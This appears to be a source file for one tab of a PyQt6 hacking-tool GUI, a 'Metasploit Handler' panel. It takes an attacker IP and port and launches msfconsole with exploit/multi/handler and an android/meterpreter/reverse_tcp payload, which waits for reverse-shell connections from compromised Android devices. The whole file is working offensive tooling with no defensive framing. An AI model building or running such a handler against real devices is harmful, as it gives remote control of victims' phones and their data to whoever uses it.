import subprocess
from PyQt6.QtWidgets import (
    QWidget, QVBoxLayout, QLabel, QPushButton, QLineEdit, QTextEdit
)
from PyQt6.QtGui import QFont
import platform

class MetasploitTab(QWidget):
    def __init__(self):
        super().__init__()

        self.layout = QVBoxLayout()
        self.setLayout(self.layout)

        self.title = QLabel(" Metasploit Handler (Linux Only)")
        self.title.setFont(QFont("Courier", 16))
        self.title.setStyleSheet("color: #00FF00;")
        self.layout.addWidget(self.title)

        self.lhost_input = QLineEdit()
        self.lhost_input.setPlaceholderText("Enter LHOST (your IP)")
        self.layout.addWidget(self.lhost_input)

        self.lport_input = QLineEdit()
        self.lport_input.setPlaceholderText("Enter LPORT (e.g., 4444)")
        self.layout.addWidget(self.lport_input)

        self.output_box = QTextEdit()
        self.output_box.setReadOnly(True)
        self.output_box.setStyleSheet("color: lime; background-color: black; font-family: Courier;")
        self.layout.addWidget(self.output_box)

        self.start_btn = QPushButton(" Launch Handler")
        self.start_btn.clicked.connect(self.launch_handler)
        self.layout.addWidget(self.start_btn)

    def launch_handler(self):
        if platform.system() != "Linux":
            self.output_box.append(" Metasploit runs only on Linux.")
            return

        lhost = self.lhost_input.text().strip()
        lport = self.lport_input.text().strip()

        if not lhost or not lport:
            self.output_box.append(" Please enter LHOST and LPORT.")
            return

        self.output_box.append(f" Starting msfconsole handler on {lhost}:{lport}")
        script = f'''
        use exploit/multi/handler
        set payload android/meterpreter/reverse_tcp
        set LHOST {lhost}
        set LPORT {lport}
        exploit
        '''
        try:
            subprocess.Popen(['msfconsole', '-q', '-x', script],
                             stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
            self.output_box.append(" Handler launched. Awaiting connections...")
        except Exception as e:
            self.output_box.append(f"Error: {str(e)}")
